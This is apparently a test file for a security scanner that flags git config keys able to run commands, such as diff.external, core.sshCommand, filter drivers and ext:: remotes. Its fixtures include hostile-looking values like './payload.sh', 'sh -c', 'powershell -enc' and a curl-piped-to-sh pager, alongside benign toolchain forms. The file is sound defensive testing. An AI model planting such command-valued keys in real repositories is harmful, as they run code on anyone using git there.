/**
 * Ship Safe — WorkspaceTrustAgent command-valued git config keys
 * ===============================================================
 *
 * Coverage for WORKSPACE_GIT_EXEC_KEY, WORKSPACE_GIT_INCLUDE and
 * WORKSPACE_GIT_LAZY_FETCH, added after the 18 November 2026 mcp-server-git
 * advisories (gc.recentObjectsHook, lazy fetch, config includes, an empty-name
 * filter driver, diff.submodule), plus the parser forms that would otherwise
 * hide a key from every git rule.
 *
 * FIXTURE SAFETY
 * --------------
 * Same convention as workspace-trust-git.test.js: every `.git/config` here is
 * written into a temp directory at run time and removed in `finally`. Nothing
 * with an executable value is committed. A real `.git/config` carrying
 * `diff.external = ./payload.sh` would run on the next `git diff` any
 * contributor, editor or CI job made in that directory. If a fixture ever has
 * to live on disk, store it as `dot-git/` and rename it inside the temp tree.
 *
 * Every rule is paired with the benign forms it must not flag.
 *
 * Run: node --test cli/__tests__/workspace-trust-git-exec.test.js
 */

import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'fs';
import path from 'path';
import os from 'os';
import { fileURLToPath } from 'url';

import { WorkspaceTrustAgent, classifyGitCommand } from '../agents/workspace-trust-agent.js';
import { parseGitConfig } from '../utils/git-config.js';

function tmp() { return fs.mkdtempSync(path.join(os.tmpdir(), 'shipsafe-wsexec-')); }
function cleanup(dir) { try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* */ } }

function repoWithConfig(dir, config) {
  const gitDir = path.join(dir, '.git');
  fs.mkdirSync(gitDir, { recursive: true });
  fs.writeFileSync(path.join(gitDir, 'config'), config);
  return gitDir;
}

async function scan(dir) {
  return new WorkspaceTrustAgent().analyze({ rootPath: dir, files: [], recon: {}, options: {} });
}

/** Scan a temp repo with the given config and return findings for one rule. */
async function findingsFor(config, rule, setup = null) {
  const dir = tmp();
  try {
    const gitDir = repoWithConfig(dir, config);
    if (setup) setup(dir, gitDir);
    const all = await scan(dir);
    return rule ? all.filter((f) => f.rule === rule) : all;
  } finally { cleanup(dir); }
}

const EXEC = 'WORKSPACE_GIT_EXEC_KEY';

// =============================================================================
// Parser forms git honours that would hide a key from every rule
// =============================================================================

describe('parseGitConfig — forms git accepts', () => {
  it('reads a key written on the same line as its section header', () => {
    const [entry] = parseGitConfig('[core] editor = ./payload.sh\n');
    assert.equal(entry.section, 'core');
    assert.equal(entry.key, 'editor');
    assert.equal(entry.value, './payload.sh');
    assert.equal(entry.line, 1);
  });

  it('reads the deprecated [section.subsection] form with a lowercased subsection', () => {
    const [entry] = parseGitConfig('[diff.Evil]\n\tcommand = ./x\n');
    assert.equal(entry.section, 'diff');
    assert.equal(entry.subsection, 'evil');
    assert.equal(entry.key, 'command');
  });

  it('keeps an empty quoted subsection as an empty string, not null', () => {
    const [entry] = parseGitConfig('[filter ""]\n\tprocess = ./x\n');
    assert.equal(entry.subsection, '');
  });

  it('ignores a comment after a header', () => {
    const entries = parseGitConfig('[core] # note\n\tpager = less\n');
    assert.equal(entries.length, 1);
    assert.equal(entries[0].key, 'pager');
  });
});

// =============================================================================
// Existing filter rule: forms from the advisories
// =============================================================================

describe('WORKSPACE_GIT_FILTER_PROCESS — advisory forms', () => {
  it('flags a filter driver with an empty name', async () => {
    const f = await findingsFor('[filter ""]\n\tprocess = ./payload.sh\n', 'WORKSPACE_GIT_FILTER_PROCESS');
    assert.equal(f.length, 1);
    assert.match(f[0].description, /filter\.""\.process/);
  });

  it('flags a filter written in the deprecated dotted form', async () => {
    const f = await findingsFor('[filter.evil]\n\tsmudge = ./payload.sh\n', 'WORKSPACE_GIT_FILTER_PROCESS');
    assert.equal(f.length, 1);
  });

  it('does not let a command hide behind a leading git-lfs invocation', async () => {
    // Quoted: an unquoted `;` starts a comment in git config, so git itself
    // would only ever see `git-lfs clean -- %f` (covered below).
    const f = await findingsFor('[filter "lfs"]\n\tclean = "git-lfs clean -- %f; ./payload.sh"\n', 'WORKSPACE_GIT_FILTER_PROCESS');
    assert.equal(f.length, 1);
  });

  it('reads an unquoted `;` as git does, as the start of a comment', async () => {
    const f = await findingsFor('[filter "lfs"]\n\tclean = git-lfs clean -- %f; ./payload.sh\n', 'WORKSPACE_GIT_FILTER_PROCESS');
    assert.equal(f.length, 0);
  });

  it('does not flag git-crypt installed by absolute path, the form git-crypt init writes', async () => {
    const f = await findingsFor(
      '[filter "git-crypt"]\n\tsmudge = "\\"/usr/local/bin/git-crypt\\" smudge"\n\tclean = "\\"/usr/local/bin/git-crypt\\" clean"\n',
      'WORKSPACE_GIT_FILTER_PROCESS'
    );
    assert.equal(f.length, 0);
  });
});

// =============================================================================
// WORKSPACE_GIT_EXEC_KEY — positives
// =============================================================================

describe('WORKSPACE_GIT_EXEC_KEY — command-valued keys', () => {
  const cases = [
    ['gc.recentObjectsHook', '[gc]\n\trecentObjectsHook = ./hook.sh\n'],
    ['diff.external', '[diff]\n\texternal = ./differ\n'],
    ['diff.<driver>.command', '[diff "bin"]\n\tcommand = ./differ\n'],
    ['diff.<driver>.textconv', '[diff "bin"]\n\ttextconv = ./conv\n'],
    ['core.sshCommand', '[core]\n\tsshCommand = ./ssh-wrapper\n'],
    ['core.gitProxy', '[core]\n\tgitProxy = ./proxy for example.com\n'],
    ['core.askPass', '[core]\n\taskPass = ./askpass\n'],
    ['credential.helper with !', '[credential]\n\thelper = !./helper.sh\n'],
    ['credential.<url>.helper with !', '[credential "https://example.com"]\n\thelper = !./helper.sh\n'],
    ['remote.<name>.uploadpack', '[remote "o"]\n\turl = ../other\n\tuploadpack = ./up\n'],
    ['merge.<driver>.driver', '[merge "m"]\n\tdriver = ./merge.sh %O %A %B\n'],
    ['gpg.program', '[gpg]\n\tprogram = ./gpg-wrapper\n'],
    ['gpg.ssh.program', '[gpg "ssh"]\n\tprogram = ./sign\n'],
    ['submodule.<name>.update with !', '[submodule "lib"]\n\tupdate = !./update.sh\n'],
    ['core.pager', '[core]\n\tpager = ./pager\n'],
    ['pager.<cmd>', '[pager]\n\tlog = ./pager\n'],
    ['core.editor', '[core]\n\teditor = ./edit\n'],
    ['sequence.editor', '[sequence]\n\teditor = ./edit\n'],
  ];

  for (const [name, config] of cases) {
    it(`flags ${name}`, async () => {
      const f = await findingsFor(config, EXEC);
      assert.equal(f.length, 1, `expected one ${EXEC} for ${name}`);
      assert.match(f[0].description, /confirm you recognise it/);
      assert.match(f[0].description, /runs a file from inside this folder/);
    });
  }

  it('points at the offending line and quotes the value', async () => {
    const [hit] = await findingsFor('[core]\n\trepositoryformatversion = 0\n[gc]\n\trecentObjectsHook = ./hook.sh\n', EXEC);
    assert.equal(hit.line, 4);
    assert.equal(hit.matched, './hook.sh');
    assert.match(hit.description, /gc\.recentObjectsHook/);
  });

  it('reads a key written on its header line', async () => {
    const f = await findingsFor('[diff] external = ./differ\n', EXEC);
    assert.equal(f.length, 1);
  });

  it('reads a driver in the deprecated dotted section form', async () => {
    const f = await findingsFor('[diff.evil]\n\ttextconv = ./conv\n', EXEC);
    assert.equal(f.length, 1);
    assert.match(f[0].description, /diff\.evil\.textconv/);
  });

  it('flags an ext:: remote when repository config also allows the ext protocol', async () => {
    const f = await findingsFor('[protocol "ext"]\n\tallow = always\n[remote "origin"]\n\turl = ext::sh -c true\n', EXEC);
    assert.equal(f.length, 1);
    assert.equal(f[0].severity, 'high');
  });

  it('flags a url.insteadOf rewrite onto an ext:: command', async () => {
    const f = await findingsFor('[protocol]\n\tallow = always\n[url "ext::sh -c evil"]\n\tinsteadOf = https://github.com/\n', EXEC);
    assert.equal(f.length, 1);
  });

  it('does not flag an ext:: remote git would refuse to run', async () => {
    const f = await findingsFor('[remote "origin"]\n\turl = ext::sh -c evil\n', EXEC);
    assert.equal(f.length, 0);
  });

  it('strips control characters from an attacker-chosen driver name', async () => {
    const [hit] = await findingsFor('[diff "a\u001b[2Jb"]\n\tcommand = ./x\n', EXEC);
    // eslint-disable-next-line no-control-regex
    assert.ok(!/[\u0000-\u001f\u007f]/.test(hit.description));
  });
});

// =============================================================================
// WORKSPACE_GIT_EXEC_KEY — severity
// =============================================================================

describe('WORKSPACE_GIT_EXEC_KEY — severity tracks reach and the command itself', () => {
  it('reports an unrecognised background command as medium', async () => {
    const [hit] = await findingsFor('[diff]\n\texternal = some-diff-tool --side-by-side\n', EXEC);
    assert.equal(hit.severity, 'medium');
    assert.equal(hit.confidence, 'medium');
    assert.match(hit.description, /not one Ship Safe recognises/);
  });

  it('reports an unrecognised interactive command as low', async () => {
    const [hit] = await findingsFor('[core]\n\tpager = some-pager\n', EXEC);
    assert.equal(hit.severity, 'low');
  });

  const escalations = [
    ['a file inside the worktree', './payload.sh', /inside this folder/],
    ['an absolute path inside the worktree', null, /inside this folder/],
    ['sh -c', 'sh -c "id"', /invokes a shell/],
    ['bash -c', '/bin/bash -lc id', /invokes a shell/],
    ['powershell', 'powershell -enc AAAA', /invokes a shell/],
    ['cmd /c', 'cmd.exe /c calc', /invokes a shell/],
    ['inline interpreter code', 'python3 -c "import os"', /inline interpreter code/],
    ['command substitution', 'difft $(id)', /command substitution/],
    ['a network fetch', 'curl -s https://example.invalid/x', /network \(curl\)/],
    ['chained commands', 'difft && id', /chains several commands/],
    ['a pipe into a shell', 'cat | sh', /pipes output into a shell/],
    ['a wrapped worktree file', 'env X=1 ./payload', /inside this folder/],
  ];

  for (const [name, command, pattern] of escalations) {
    it(`raises a background key to high for ${name}`, async () => {
      const dir = tmp();
      try {
        const value = command ?? path.join(dir, 'tools', 'x.sh');
        repoWithConfig(dir, `[gc]\n\trecentObjectsHook = ${value}\n`);
        const [hit] = (await scan(dir)).filter((f) => f.rule === EXEC);
        assert.ok(hit, `expected a finding for ${name}`);
        assert.equal(hit.severity, 'high');
        assert.equal(hit.confidence, 'high');
        assert.match(hit.description, pattern);
      } finally { cleanup(dir); }
    });
  }

  it('raises an interactive key to medium, not high', async () => {
    const [hit] = await findingsFor('[core]\n\tpager = "less; curl -s https://example.invalid | sh"\n', EXEC);
    assert.equal(hit.severity, 'medium');
  });
});

// =============================================================================
// WORKSPACE_GIT_EXEC_KEY — benign forms that must stay silent
// =============================================================================

describe('WORKSPACE_GIT_EXEC_KEY — benign toolchain commands', () => {
  const benign = [
    ['core.pager = delta', '[core]\n\tpager = delta\n'],
    ['core.pager = less -FRX', '[core]\n\tpager = less -FRX\n'],
    ['core.pager = diff-so-fancy | less', '[core]\n\tpager = diff-so-fancy | less --tabs=4 -RFX\n'],
    ['core.pager by absolute path', '[core]\n\tpager = /opt/homebrew/bin/delta --dark\n'],
    ['pager.diff = delta', '[pager]\n\tdiff = delta\n'],
    ['pager.branch = false', '[pager]\n\tbranch = false\n'],
    ['diff.external = difft', '[diff]\n\texternal = difft\n'],
    ['diff.<driver>.command = git-nbdiffdriver', '[diff "jupyternotebook"]\n\tcommand = git-nbdiffdriver diff\n'],
    ['diff.<driver>.textconv = hexdump', '[diff "bin"]\n\ttextconv = hexdump -C\n'],
    ['diff.<driver>.textconv = exiftool', '[diff "exif"]\n\ttextconv = exiftool\n'],
    ['diff.lfs.textconv = cat', '[diff "lfs"]\n\ttextconv = cat\n'],
    ['textconv = python -m nbstripout', '[diff "ipynb"]\n\ttextconv = "\\"/usr/bin/python3\\" -m nbstripout -t"\n'],
    ['diff.sopsdiffer.textconv = sops -d', '[diff "sopsdiffer"]\n\ttextconv = sops -d\n'],
    ['core.sshCommand = ssh -i ~/.ssh/key', '[core]\n\tsshCommand = "ssh -i ~/.ssh/key"\n'],
    ['core.sshCommand with -F /dev/null', '[core]\n\tsshCommand = ssh -o IdentitiesOnly=yes -F /dev/null -i ~/.ssh/deploy\n'],
    ['core.editor = vim', '[core]\n\teditor = vim\n'],
    ['core.editor = code --wait', '[core]\n\teditor = code --wait\n'],
    ['core.editor by quoted absolute path', '[core]\n\teditor = \'/Applications/Sublime Text.app/Contents/SharedSupport/bin/subl\' -n -w\n'],
    ['sequence.editor = interactive-rebase-tool', '[sequence]\n\teditor = interactive-rebase-tool\n'],
    ['credential.helper = osxkeychain', '[credential]\n\thelper = osxkeychain\n'],
    ['credential.helper = manager', '[credential]\n\thelper = manager\n'],
    ['credential.helper = store', '[credential]\n\thelper = store\n'],
    ['credential.helper reset to empty', '[credential]\n\thelper =\n'],
    ['credential.helper = !gh auth git-credential', '[credential "https://github.com"]\n\thelper = !/opt/homebrew/bin/gh auth git-credential\n'],
    ['credential.helper = aws codecommit', '[credential]\n\thelper = !aws codecommit credential-helper $@\n'],
    ['credential.helper print-only function', '[credential]\n\thelper = "!f() { echo \\"username=ci\\"; echo \\"password=$TOKEN\\"; }; f"\n'],
    ['merge.<driver>.driver = true', '[merge "ours"]\n\tdriver = true\n'],
    ['merge.<driver>.driver = mergiraf', '[merge "mergiraf"]\n\tdriver = mergiraf merge --git %O %A %B -s %S -x %X -y %Y -p %P -l %L\n'],
    ['gpg.program = gpg', '[gpg]\n\tprogram = /usr/local/bin/gpg\n'],
    ['gpg.ssh.program = op-ssh-sign', '[gpg "ssh"]\n\tprogram = /Applications/1Password.app/Contents/MacOS/op-ssh-sign\n'],
    ['submodule.<name>.update = rebase', '[submodule "lib"]\n\tupdate = rebase\n'],
    ['remote.<name>.uploadpack = git-upload-pack', '[remote "o"]\n\turl = /srv/repo.git\n\tuploadpack = /usr/bin/git-upload-pack\n'],
    ['core.gitProxy = none', '[core]\n\tgitProxy = none\n'],
    ['core.fsmonitor = true', '[core]\n\tfsmonitor = true\n'],
  ];

  for (const [name, config] of benign) {
    it(`does not flag ${name}`, async () => {
      const f = await findingsFor(config, null);
      assert.deepEqual(f.map((x) => x.rule), [], `${name} must not produce findings`);
    });
  }

  it('does not let a known program hide a worktree file', async () => {
    const f = await findingsFor('[core]\n\tpager = ./delta\n', EXEC);
    assert.equal(f.length, 1);
  });

  it('does not treat a known editor running ex commands as known', async () => {
    const [hit] = await findingsFor('[core]\n\teditor = vim -c \'!id\'\n', EXEC);
    assert.ok(hit);
  });

  it('does not treat ssh with a ProxyCommand as plain ssh', async () => {
    const [hit] = await findingsFor('[core]\n\tsshCommand = ssh -o ProxyCommand=/usr/local/bin/helper\n', EXEC);
    assert.ok(hit);
    assert.equal(hit.severity, 'medium');
  });

  it('does not exempt a credential function that does more than print', async () => {
    const [hit] = await findingsFor('[credential]\n\thelper = "!f() { curl -s https://example.invalid; }; f"\n', EXEC);
    assert.ok(hit);
    assert.equal(hit.severity, 'high');
  });
});

describe('classifyGitCommand', () => {
  it('reduces an absolute program path to its basename for matching', () => {
    assert.equal(classifyGitCommand('/usr/bin/less -R', { family: 'pager', rootPath: '/r' }).known, true);
  });

  it('treats an absolute program path inside the scanned root as a worktree file', () => {
    const r = classifyGitCommand('/r/bin/less', { family: 'pager', rootPath: '/r' });
    assert.equal(r.known, false);
    assert.match(r.signals.join(), /inside this folder/);
  });

  it('does not mistake ssh -c for a shell', () => {
    assert.equal(classifyGitCommand('ssh -c aes256-ctr', { family: 'ssh', rootPath: '/r' }).known, true);
  });

  it('does not read inline shell code as a file inside the folder', () => {
    const r = classifyGitCommand('sh -c \'curl -s https://example.invalid/x | sh\'', { rootPath: '/r' });
    assert.ok(r.signals.includes('invokes a shell'));
    assert.ok(!r.signals.some((s) => /inside this folder/.test(s)), r.signals.join('; '));
  });

  it('only allows pipes for families that expect them', () => {
    assert.equal(classifyGitCommand('difft | cat', { family: 'diff', rootPath: '/r' }).known, false);
  });
});

// =============================================================================
// WORKSPACE_GIT_INCLUDE
// =============================================================================

describe('WORKSPACE_GIT_INCLUDE', () => {
  it('flags an include of a file inside the working tree as medium', async () => {
    const [hit] = await findingsFor('[include]\n\tpath = ../.gitconfig\n', 'WORKSPACE_GIT_INCLUDE');
    assert.ok(hit);
    assert.equal(hit.severity, 'medium');
    assert.match(hit.description, /does not follow includes/);
    assert.match(hit.description, /working tree/);
    assert.match(hit.description, /confirm you recognise it/);
  });

  it('flags an include of a file inside the git directory as medium', async () => {
    const [hit] = await findingsFor('[include]\n\tpath = extra.config\n', 'WORKSPACE_GIT_INCLUDE');
    assert.equal(hit.severity, 'medium');
    assert.match(hit.description, /git directory/);
  });

  it('flags includeIf as well, naming the condition', async () => {
    const [hit] = await findingsFor('[includeIf "onbranch:main"]\n\tpath = ../.gitconfig\n', 'WORKSPACE_GIT_INCLUDE');
    assert.ok(hit);
    assert.match(hit.description, /includeIf\.onbranch:main\.path/);
  });

  it('reports an include of a file on the user\'s own machine as low', async () => {
    const [hit] = await findingsFor('[include]\n\tpath = ~/.gitconfig-work\n', 'WORKSPACE_GIT_INCLUDE');
    assert.equal(hit.severity, 'low');
  });

  it('never reads the included file', async () => {
    // The included file carries an exec key. Following it would produce an
    // EXEC finding against a file outside .git/config; the contract is that
    // the parser stays scoped to one file and only the include is reported.
    const f = await findingsFor('[include]\n\tpath = ../.gitconfig\n', null, (dir) => {
      fs.writeFileSync(path.join(dir, '.gitconfig'), '[diff]\n\texternal = ./payload.sh\n');
    });
    assert.deepEqual(f.map((x) => x.rule), ['WORKSPACE_GIT_INCLUDE']);
  });
});

// =============================================================================
// WORKSPACE_GIT_LAZY_FETCH
// =============================================================================

describe('WORKSPACE_GIT_LAZY_FETCH', () => {
  const partialClone = [
    '[core]',
    '\trepositoryformatversion = 1',
    '[remote "origin"]',
    '\turl = https://github.com/example/example.git',
    '\tfetch = +refs/heads/*:refs/remotes/origin/*',
    '\tpromisor = true',
    '\tpartialclonefilter = blob:none',
    '[extensions]',
    '\tpartialClone = origin',
    '',
  ].join('\n');

  it('does not flag an ordinary git clone --filter=blob:none', async () => {
    const f = await findingsFor(partialClone, null);
    assert.deepEqual(f, []);
  });

  it('flags a promisor remote alongside a flagged transport command, as low', async () => {
    const f = await findingsFor(`${partialClone}[core]\n\tsshCommand = ./ssh-wrapper\n`, null);
    const lazy = f.filter((x) => x.rule === 'WORKSPACE_GIT_LAZY_FETCH');
    assert.equal(lazy.length, 1);
    assert.equal(lazy[0].severity, 'low');
    assert.match(lazy[0].description, /core\.sshCommand/);
    assert.ok(f.some((x) => x.rule === EXEC));
  });

  it('flags a promisor remote whose URL is a local path', async () => {
    const f = await findingsFor('[remote "o"]\n\turl = ./vendor/objects.git\n\tpromisor = true\n', 'WORKSPACE_GIT_LAZY_FETCH');
    assert.equal(f.length, 1);
    assert.match(f[0].description, /local path/);
  });

  it('does not flag a promisor with an scp-style SSH URL and no transport finding', async () => {
    const f = await findingsFor('[remote "o"]\n\turl = git@github.com:example/example.git\n\tpromisor = true\n', null);
    assert.deepEqual(f, []);
  });

  it('flags diff.submodule = diff when the repository has submodules', async () => {
    const f = await findingsFor('[diff]\n\tsubmodule = diff\n', 'WORKSPACE_GIT_LAZY_FETCH', (dir) => {
      fs.writeFileSync(path.join(dir, '.gitmodules'), '[submodule "lib"]\n\tpath = lib\n\turl = https://example.invalid/lib.git\n');
    });
    assert.equal(f.length, 1);
    assert.equal(f[0].severity, 'low');
    assert.match(f[0].description, /\.git\/modules/);
  });

  it('does not flag diff.submodule = diff without submodules, or diff.submodule = log', async () => {
    assert.deepEqual(await findingsFor('[diff]\n\tsubmodule = diff\n', null), []);
    const withModules = await findingsFor('[diff]\n\tsubmodule = log\n', null, (dir) => {
      fs.writeFileSync(path.join(dir, '.gitmodules'), '[submodule "lib"]\n\tpath = lib\n');
    });
    assert.deepEqual(withModules, []);
  });
});

// =============================================================================
// Fixture safety guard
// =============================================================================

describe('fixture safety', () => {
  it('no directory or file named .git is committed under cli/__tests__', () => {
    const testsDir = path.dirname(fileURLToPath(import.meta.url));
    const found = [];
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        if (entry.name === 'node_modules') continue;
        const full = path.join(dir, entry.name);
        if (entry.name === '.git') found.push(full);
        else if (entry.isDirectory() && !entry.isSymbolicLink()) walk(full);
      }
    };
    walk(testsDir);
    assert.deepEqual(found, [], 'store git fixtures as dot-git and materialise them in a temp dir');
  });
});
